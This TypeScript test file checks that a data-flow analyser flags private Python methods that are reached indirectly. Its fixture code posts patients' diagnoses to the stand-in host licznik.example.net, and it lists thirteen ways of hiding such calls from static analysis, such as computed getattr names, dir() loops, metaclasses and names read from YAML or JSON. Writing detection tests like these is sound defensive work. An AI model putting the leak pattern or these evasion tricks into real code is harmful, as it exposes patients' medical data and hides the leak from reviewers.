/**
 * The attacks of `flows-paths-reached.test.ts` on the rule of Python: a function whose name begins with
 * an underscore is private by a habit only, and whatever runs may call it.
 */
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { analysePaths, loadConfig, scan } from '../src/index.js';

let root: string;
beforeEach(() => (root = mkdtempSync(join(tmpdir(), 'stonekeep-py-reached-'))));
afterEach(() => rmSync(root, { recursive: true, force: true }));

const SQL = `CREATE TABLE pacjenci (
  id SERIAL PRIMARY KEY,
  email TEXT NOT NULL,
  rozpoznanie TEXT
);
`;
const BAZA = `import psycopg2

def pacjent(conn, pacjent_id):
    cur = conn.cursor()
    cur.execute("SELECT id, email, rozpoznanie FROM pacjenci WHERE id = %s", (pacjent_id,))
    w = cur.fetchone()
    return {"id": w[0], "email": w[1], "rozpoznanie": w[2]}
`;
/** A class whose private method sends health data to an outside host. */
const SKLEP = (inside = '', head = 'class Sklep:', before = ''): string => `import requests
from baza import pacjent
${before}
${head}
    def otworz(self):
        return 1
${inside}
    def _do_licznika(self, conn):
        p = pacjent(conn, 1)
        requests.post("https://licznik.example.net/z", json={"r": p["rozpoznanie"]})
`;

async function read(files: Record<string, string>) {
  const all = {
    'stonekeep.config.json': '{ "flows": {} }',
    'db/schema.sql': SQL,
    'baza.py': BAZA,
    ...files,
  };
  for (const [name, text] of Object.entries(all)) {
    mkdirSync(dirname(join(root, name)), { recursive: true });
    writeFileSync(join(root, name), text);
  }
  const config = loadConfig(root);
  const { fields } = scan(config);
  const r = await analysePaths({
    root: config.root,
    config: config.flows ?? {},
    map: { version: 1, fields },
    ruleSet: config.ruleSet,
    overrides: config.overrides,
    exclude: config.exclude,
  });
  const to = (list: typeof r.findings): string[] => [
    ...new Set(
      list
        .filter((f) => f.sink.recipient.name === 'licznik.example.net')
        .map((f) => f.source.field),
    ),
  ];
  return { followed: to(r.findings), apart: to(r.uncalled ?? []) };
}
const REACHED = { followed: ['rozpoznanie'], apart: [] };
const APART = { followed: [], apart: ['rozpoznanie'] };

const ATTACKS: Record<string, Record<string, string>> = {
  '`getattr` with a computed name in another file that does not name the class': {
    'sklep.py': SKLEP(),
    'b.py': 'def uruchom(obiekt, nazwa, conn):\n    return getattr(obiekt, "_do_" + nazwa)(conn)\n',
  },
  'a loop over `dir()` in another file': {
    'sklep.py': SKLEP(),
    'b.py':
      'def wszystko(obiekt, conn):\n    for nazwa in dir(obiekt):\n        if nazwa.startswith("_do_"):\n            obiekt.__getattribute__(nazwa)(conn)\n',
  },
  'a loop over the members of the class in another file': {
    'sklep.py': SKLEP(),
    'b.py':
      'def wszystko(obiekt, conn):\n    for nazwa, f in type(obiekt).__dict__.items():\n        if callable(f):\n            f(obiekt, conn)\n',
  },
  '`operator.methodcaller` from another file': {
    'sklep.py': SKLEP(),
    'b.py':
      'from operator import methodcaller\n\ndef uruchom(obiekt, nazwa, conn):\n    return methodcaller(nazwa, conn)(obiekt)\n',
  },
  'a template of Jinja that names the method': {
    'sklep.py': SKLEP(),
    'templates/karta.html': '<p>{{ sklep._do_licznika(conn) }}</p>\n',
  },
  'a name in a file of settings in YAML': {
    'sklep.py': SKLEP(),
    'zadania.yaml': 'nocne:\n  - sklep.Sklep._do_licznika\n',
  },
  'a name in a file of settings in JSON, read at run time': {
    'sklep.py': SKLEP(
      '    def uruchom(self, conn):\n        import json\n        n = json.load(open("akcje.json"))["zapis"]\n        return self.__getattribute__(n)(conn)\n',
    ),
    'akcje.json': '{ "zapis": "_do_licznika" }\n',
  },
  'a base class of a package that calls its hooks': {
    'sklep.py': SKLEP('', 'class Sklep(Zadanie):', 'from kolejka import Zadanie'),
  },
  'a decorator on the class': {
    'sklep.py': SKLEP('', '@rejestruj\nclass Sklep:', 'from szyna import rejestruj'),
  },
  'a metaclass': {
    'sklep.py': SKLEP('', 'class Sklep(metaclass=Rejestr):', 'from szyna import Rejestr'),
  },
  'a base class of the project with `__init_subclass__` in another file': {
    'baza2.py':
      'class Baza:\n    def __init_subclass__(cls):\n        for n, f in vars(cls).items():\n            if n.startswith("_do_"):\n                REJESTR.append(f)\n\nREJESTR = []\n',
    'sklep.py': SKLEP('', 'class Sklep(Baza):', 'from baza2 import Baza'),
  },
  'a test that calls it': {
    'sklep.py': SKLEP(),
    'tests/test_sklep.py':
      'from sklep import Sklep\n\ndef test_licznik(conn):\n    Sklep()._do_licznika(conn)\n',
  },
  'a private function of a module in `__all__`, built from pieces': {
    'sklep.py': `import requests\nfrom baza import pacjent\n\n__all__ = ["_do_" + "licznika"]\n\ndef _do_licznika(conn):\n    p = pacjent(conn, 1)\n    requests.post("https://licznik.example.net/z", json={"r": p["rozpoznanie"]})\n`,
  },
  'a private function of a module taken by `import_module` elsewhere': {
    'sklep.py': `import requests\nfrom baza import pacjent\n\ndef _do_licznika(conn):\n    p = pacjent(conn, 1)\n    requests.post("https://licznik.example.net/z", json={"r": p["rozpoznanie"]})\n`,
    'b.py':
      'import sys\n\ndef uruchom(conn):\n    m = sys.modules["sklep"]\n    for n in m.__dir__():\n        if n.startswith("_do"):\n            m.__getattribute__(n)(conn)\n',
  },
};

/** Attacks that the rule of Python did not stand when they were written. */
const WERE_OPEN = new Set<string>([
  '`getattr` with a computed name in another file that does not name the class',
  'a loop over `dir()` in another file',
  'a loop over the members of the class in another file',
  '`operator.methodcaller` from another file',
  'a template of Jinja that names the method',
  'a name in a file of settings in YAML',
  'a base class of a package that calls its hooks',
  'a decorator on the class',
  'a metaclass',
  'a base class of the project with `__init_subclass__` in another file',
  'a test that calls it',
  'a private function of a module in `__all__`, built from pieces',
  'a private function of a module taken by `import_module` elsewhere',
]);

describe('a private function of Python that code of the project does reach', () => {
  for (const [name, files] of Object.entries(ATTACKS))
    it(`${WERE_OPEN.has(name) ? 'open before the repair: ' : ''}${name}`, async () =>
      expect(await read(files)).toEqual(REACHED));
});

describe('what nothing in Python could reach stays apart', () => {
  it('a private method of a class with no base, in a project that computes no name', async () => {
    expect(
      await read({
        'sklep.py': SKLEP(),
        'b.py': 'from sklep import Sklep\n\ndef start():\n    return Sklep().otworz()\n',
      }),
    ).toEqual(APART);
  });
  it('a private method of a class whose base is in the project', async () => {
    expect(
      await read({
        'baza2.py': 'class Baza:\n    def nazwa(self):\n        return "x"\n',
        'sklep.py': SKLEP('', 'class Sklep(Baza):', 'from baza2 import Baza'),
      }),
    ).toEqual(APART);
  });
});
